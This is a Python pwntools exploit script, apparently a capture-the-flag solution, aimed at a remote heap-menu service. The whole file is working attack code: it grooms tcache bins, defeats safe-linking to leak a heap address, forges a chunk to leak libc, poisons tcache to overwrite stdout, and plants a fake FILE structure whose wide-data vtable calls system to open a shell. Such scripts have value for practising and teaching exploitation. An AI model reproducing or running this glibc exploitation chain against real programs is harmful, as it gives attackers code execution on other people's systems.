#!/usr/bin/env python3
from pwn import *

# context.log_level = 'debug'
# io = process('./service')
io = remote('0.cloud.chals.io', 15565)

def claim(slot, size):
    io.sendlineafter(b'cmd> ', b'1')
    io.sendline(str(slot).encode())
    io.sendline(str(size).encode())

def release(slot):
    io.sendlineafter(b'cmd> ', b'3')
    io.sendline(str(slot).encode())

def write(slot, data):
    io.sendlineafter(b'cmd> ', b'4')
    io.sendline(str(slot).encode())
    io.sendline(str(len(data)).encode())
    io.sendline(data.hex().encode())

def inspect(slot, off, n):
    io.sendlineafter(b'cmd> ', b'5')
    io.sendline(str(slot).encode())
    io.sendline(str(off).encode())
    io.sendline(str(n).encode())
    io.recvuntil(b'length> ')
    return bytes.fromhex(io.recvline().strip().decode())

for i in range(7):
    claim(i, 0xf8)
for i in range(7, 14):
    claim(i, 0x88)

A, B, V, G, W, OVER = 14, 15, 16, 17, 18, 20
claim(A, 0x88)
claim(B, 0xf8)
claim(V, 0xf8)
claim(G, 0x88)
claim(W, 0xf8)

release(13)
key = u64(inspect(13, 0, 8))
release(12)
enc = u64(inspect(12, 0, 8))
slot13 = enc ^ key
if slot13 & 0xfff < 0x90:
    slot13 = enc ^ (key - 1)
# log.info('slot13: ' + hex(slot13))
claim(12, 0x88)
claim(13, 0x88)

a_chunk = slot13 + 0x80
fake = a_chunk + 0x10
b_user = a_chunk + 0xa0
w_user = a_chunk + 0x330

write(A, p64(0) + p64(0x181) + p64(fake) + p64(fake))
write(B, b'B' * 0xf0 + p64(0x180))
# gdb.attach(io)
for i in range(7):
    release(i)
release(V)

libc = u64(inspect(A, 0x10, 8)) - 0x203b20
log.info('libc: ' + hex(libc))

stdout = libc + 0x2045c0
system = libc + 0x58750
# system = libc + 0x58780
lock = libc + 0x205710
wfile_jumps = libc + 0x202228

claim(OVER, 0x88)
claim(0, 0xf8)
release(B)
write(OVER, b'C' * 0x70 + p64(0) + p64(0x101) + p64(stdout ^ (b_user >> 12)))
claim(1, 0xf8)
claim(2, 0xf8)
# print(inspect(2, 0, 4).hex())

wide = b'\0' * 0xa8 + p64(system)
wide = wide.ljust(0xe0, b'\0') + p64(w_user + 0x40)
write(W, wide)

fp = b'  sh'.ljust(0x88, b'\0') + p64(lock)
fp = fp.ljust(0xa0, b'\0') + p64(w_user)
fp = fp.ljust(0xd8, b'\0') + p64(wfile_jumps - 0x20)
write(2, fp)

io.interactive()
